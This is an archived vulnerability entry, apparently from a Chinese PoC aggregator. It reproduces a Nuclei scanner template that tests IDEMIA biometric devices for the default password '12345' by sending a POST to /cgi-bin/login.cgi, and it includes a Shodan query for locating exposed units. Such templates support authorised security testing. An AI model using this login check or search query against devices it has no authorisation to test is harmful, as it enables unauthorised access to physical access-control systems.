---
title: 'idemia-biometrics-default-login: IDEMIA BIOMetrics - Default Login'
cve: ''
severity: 中危
type: ''
vendor: idemia
product: idemia-biometrics-default-login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/idemia/idemia-biometrics-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BDPi71W4upZcQ65zvm-qvtaem1bQLvFCwq3sCytDBVzedTM8I-vQbpzff6PH_FUsOBaMGL_0_kn6S3a8V0bCYA9mU1FRzo3pR--X8r-zf-8
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/idemia/idemia-biometrics-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10126
- https://github.com/projectdiscovery/nuclei-templates/issues/1819
- https://s4e.io/tools/idemia-biometrics-default-login-scanner
- https://biometricdevices.idemia.com/login?locale=us
- https://biometricdevices.idemia.com/s/
---

# idemia-biometrics-default-login: IDEMIA BIOMetrics - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BDPi71W4upZcQ65zvm-qvtaem1bQLvFCwq3sCytDBVzedTM8I-vQbpzff6PH_FUsOBaMGL_0_kn6S3a8V0bCYA9mU1FRzo3pR--X8r-zf-8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：idemia-biometrics-default-login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IDEMIA BIOMetrics application default login credentials were discovered.

## PoC

```yaml
id: idemia-biometrics-default-login

info:
  name: IDEMIA BIOMetrics - Default Login
  author: Techryptic (@Tech)
  severity: medium
  description: |
    IDEMIA BIOMetrics application  default login credentials were discovered.
  reference:
    - https://www.google.com/search?q=idemia+password%3D+%2212345%22
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
    cpe: cpe:2.3:h:idemia:sigma_wide:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"IDEMIA"
    product: sigma_wide
    vendor: idemia
  tags: idemia,biometrics,default-login,vuln

http:
  - raw:
      - |
        POST /cgi-bin/login.cgi HTTP/1.1
        Host: {{Hostname}}

        password={{password}}

    payloads:
      password:
        - "12345"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'document.cookie ="session_id'
          - 'MA5G_general_configurations.htm'
        condition: and

      - type: word
        part: body
        words:
          - "Invalid Password"
        negative: true

      - type: status
        status:
          - 200
# digest: 490a0046304402200c8b4723466658c1a85ab7fb18fd391d4575fe9949ed9c4eef6ba1c30b3a2261022027b06a0ab65d7dfabf9f819087f322191fb1153a0bc07b0029e6534c96c88003:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_idemia-biometrics-default-login-idemia-biometrics-default-login.yaml`](../../pocs/2025/2025_idemia-biometrics-default-login-idemia-biometrics-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/idemia/idemia-biometrics-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/10126
- https://github.com/projectdiscovery/nuclei-templates/issues/1819
- https://s4e.io/tools/idemia-biometrics-default-login-scanner
- https://biometricdevices.idemia.com/login?locale=us
- https://biometricdevices.idemia.com/s/
